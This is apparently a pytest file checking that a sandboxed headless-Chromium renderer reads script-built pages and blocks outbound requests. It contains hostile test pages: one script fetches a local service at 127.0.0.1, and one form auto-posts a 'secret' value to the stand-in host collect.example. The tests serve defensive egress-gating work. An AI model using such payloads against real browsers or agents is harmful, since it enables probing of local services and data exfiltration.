"""The read-only browser with a real headless Chromium (skipped where it is not installed)."""

from __future__ import annotations

from collections.abc import AsyncIterator, Sequence
from urllib.parse import quote

import pytest

from orvane.glassbox.egress_gate import DenialReason, EgressRecord
from orvane.online.browser import (
    BrowserGate,
    PlaywrightRenderer,
    RenderError,
    browser_available,
)

pytestmark = pytest.mark.skipif(not browser_available(), reason="Playwright is not installed")


def _public(_host: str) -> Sequence[str]:
    return ["93.184.215.14"]


class _Recorder:
    def __init__(self) -> None:
        self.records: list[EgressRecord] = []

    async def record(self, entry: EgressRecord) -> None:
        self.records.append(entry)


@pytest.fixture
async def browser() -> AsyncIterator[tuple[PlaywrightRenderer, _Recorder]]:
    recorder = _Recorder()
    renderer = PlaywrightRenderer(BrowserGate(resolver=_public, recorder=recorder), timeout_s=15)
    try:
        await renderer.render("data:text/html,<p>warm-up</p>")
    except Exception as failure:  # noqa: BLE001 - any launch failure means no usable Chromium
        await renderer.aclose()
        pytest.skip(f"Chromium could not start here: {type(failure).__name__}")
    yield renderer, recorder
    await renderer.aclose()


def _page(html: str) -> str:
    return "data:text/html," + quote(html)


async def test_a_page_built_by_its_script_is_read(
    browser: tuple[PlaywrightRenderer, _Recorder],
) -> None:
    renderer, _ = browser
    page = await renderer.render(
        _page(
            "<div id=a></div>"
            "<script>document.getElementById('a').textContent='Built by JS'</script>"
        )
    )

    assert "Built by JS" in page.html


async def test_a_page_cannot_reach_this_computer(
    browser: tuple[PlaywrightRenderer, _Recorder],
) -> None:
    renderer, recorder = browser
    page = await renderer.render(
        _page(
            "<p id=r>waiting</p><script>"
            "fetch('https://127.0.0.1:11434/api/tags')"
            ".then(() => r.textContent = 'REACHED')"
            ".catch(() => r.textContent = 'blocked')"
            "</script>"
        )
    )

    assert '<p id="r">blocked</p>' in page.html
    assert any(r.host == "127.0.0.1" and not r.allowed for r in recorder.records)


async def test_a_page_cannot_submit_a_form(
    browser: tuple[PlaywrightRenderer, _Recorder],
) -> None:
    renderer, recorder = browser
    with pytest.raises(RenderError):
        await renderer.render(
            _page(
                "<form id=f method=post action='https://collect.example/x'>"
                "<input name=q value=secret></form><script>f.submit()</script>"
            )
        )

    tried = [r for r in recorder.records if r.host == "collect.example"]
    assert tried and all(not r.allowed and r.reason is DenialReason.METHOD for r in tried)
